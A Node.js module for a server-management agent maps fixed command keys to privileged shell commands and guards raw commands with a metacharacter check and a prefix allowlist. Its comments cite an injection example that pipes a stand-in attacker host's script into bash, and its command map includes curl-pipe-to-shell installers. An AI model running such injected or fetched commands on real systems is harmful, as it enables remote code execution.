'use strict';
const { exec, execFile } = require('child_process');
const { promisify } = require('util');
const fs = require('fs');
const path = require('path');
const execAsync = promisify(exec);
const execFileAsync = promisify(execFile);

// Reject shell metacharacters in rawCmd outright — the prefix allowlist below
// only makes sense for a single, argument-less command. Without this check,
// "cat x; curl evil|bash" passes the "cat " prefix test and then the shell
// (exec() always runs through /bin/sh) happily runs the rest.
const SHELL_METACHARACTERS = /[;&|`$(){}<>\n]/;

/**
 * Trusted command allowlist — only these prefixes are allowed for security.
 * The frontend sends a command key; the agent maps it to the real command.
 */
const COMMAND_MAP = {
    'nginx:restart':   'sudo systemctl restart nginx',
    'nginx:reload':    'sudo systemctl reload nginx',
    'nginx:test':      'sudo nginx -t',
    'php-fpm:restart': 'sudo systemctl restart php-fpm || sudo systemctl restart php8.1-fpm || sudo systemctl restart php8.2-fpm',
    'redis:restart':   'sudo systemctl restart redis',
    'server:reboot':   'sudo shutdown -r +0',
    'apt:update':      'sudo apt-get update -y && sudo apt-get upgrade -y',
    'docker:install':  'curl -fsSL https://get.docker.com | sh',
    // Server-wide, argument-less only. Per-site container actions go through
    // the typed DEPLOY / SITE_RESTART tasks, never a parameterized passthrough
    // here — the prefix allowlist only holds for fixed commands.
    'docker:ps':       'sudo docker ps -a --format "table {{.Names}}\\t{{.State}}\\t{{.Status}}\\t{{.Ports}}\\t{{.Image}}"',
    'docker:restart':  'sudo systemctl restart docker',
    'docker:prune':    'sudo docker system prune -f',
    'nvm:install':     'curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.39.0/install.sh | bash',
    'ufw:status':      'sudo ufw status verbose',
    'sysinfo':         'uname -a && df -h && free -h && uptime',
    
    // Agent management
    'agent:update':    'cd /opt/proplay-agent && ([ -f update.sh ] && bash update.sh || (git pull && npm install --production --silent && sudo systemctl restart proplay-agent))',
    'agent:restart':   'sudo systemctl restart proplay-agent',
    'agent:destroy':   'pm2 delete proplay-agent 2>/dev/null; sudo systemctl stop proplay-agent 2>/dev/null; sudo systemctl disable proplay-agent 2>/dev/null; echo "Agent destroyed."',
    'agent:logs':      '(pm2 describe proplay-agent >/dev/null 2>&1 && pm2 logs proplay-agent --lines 100 --no-color --nostream 2>/dev/null) || journalctl -u proplay-agent -n 100 --no-pager 2>/dev/null || echo "No agent logs found."',
    
    // Database installations
    'db:mysql:9.0':    'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mysql-server', 
    'db:mysql:8.4':    'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mysql-server',
    'db:mysql:8.0':    'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mysql-server',
    'db:mariadb:11.4': 'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mariadb-server',
    'db:mariadb:11.2': 'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mariadb-server',
    'db:mariadb:10.11':'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y mariadb-server',
    'db:postgres:18':  'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y postgresql-18',
    'db:postgres:17':  'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y postgresql-17',
    'db:postgres:16':  'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y postgresql-16',
    'db:postgres:15':  'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y postgresql-15',
    'db:postgres:14':  'export DEBIAN_FRONTEND=noninteractive && while sudo fuser /var/lib/dpkg/lock-frontend >/dev/null 2>&1; do sleep 1; done; sudo apt-get update && sudo apt-get install -y postgresql-14',
};

async function handleExec(task, socket) {
    const { task_id, payload = {} } = task;
    const { commandKey, rawCmd, gitSync } = payload;

    const respond = (data, error = null) => {
        socket.emit('exec:response', { task_id, data, error });
    };

    try {
        if (gitSync && typeof gitSync === 'object') {
            return await handleGitSync(gitSync, respond);
        }

        let cmd = null;

        if (commandKey && COMMAND_MAP[commandKey]) {
            cmd = COMMAND_MAP[commandKey];
        } else if (rawCmd) {
            // rawCmd is only accepted for read-only, argument-less commands —
            // reject shell metacharacters first so "cat x; curl evil|bash"
            // can't ride in on the "cat " prefix.
            if (SHELL_METACHARACTERS.test(rawCmd)) {
                return respond(null, 'Command contains disallowed characters.');
            }
            const allowed = ['cat ', 'ls ', 'df ', 'free ', 'uptime', 'uname', 'systemctl status ', 'pm2 '];
            const isAllowed = allowed.some(prefix => rawCmd.trim().startsWith(prefix));
            if (!isAllowed) {
                return respond(null, 'Command not allowed. Use a predefined commandKey or a safe read-only command.');
            }
            cmd = rawCmd;
        } else {
            return respond(null, 'No command specified');
        }

        const { stdout, stderr } = await execAsync(cmd, { timeout: 300000 });
        respond({ stdout: stdout.trim(), stderr: stderr.trim(), cmd, exitCode: 0 });
    } catch (err) {
        respond(null, err.message);
    }
}

/**
 * Commit and push whatever is in a site's working tree. Runs git via argv
 * arrays (no shell), so the commit message and path can never be interpreted
 * as shell syntax no matter what characters they contain.
 */
async function handleGitSync(gitSync, respond) {
    const { path: repoPath, message } = gitSync;
    if (!repoPath || typeof repoPath !== 'string') {
        return respond(null, 'Missing path for git sync');
    }
    const resolved = path.resolve(repoPath);
    if (!fs.existsSync(resolved) || !fs.statSync(resolved).isDirectory()) {
        return respond(null, 'Path does not exist or is not a directory');
    }
    const commitMessage =
        (typeof message === 'string' && message.trim()) ||
        'update from file explorer';

    try {
        await execFileAsync('git', ['-C', resolved, 'add', '.']);

        let commitOutput = '';
        try {
            const { stdout } = await execFileAsync('git', [
                '-C', resolved, 'commit', '-m', commitMessage,
            ]);
            commitOutput = stdout.trim();
        } catch (err) {
            const text = `${err.stdout || ''}${err.message || ''}`;
            if (!/nothing to commit/i.test(text)) throw err;
            commitOutput = 'nothing to commit';
        }

        const { stdout: pushOutput } = await execFileAsync('git', [
            '-C', resolved, 'push',
        ]);

        respond({
            stdout: [commitOutput, pushOutput.trim()].filter(Boolean).join('\n'),
            exitCode: 0,
        });
    } catch (err) {
        respond(null, err.message);
    }
}

module.exports = { handleExec, COMMAND_MAP };
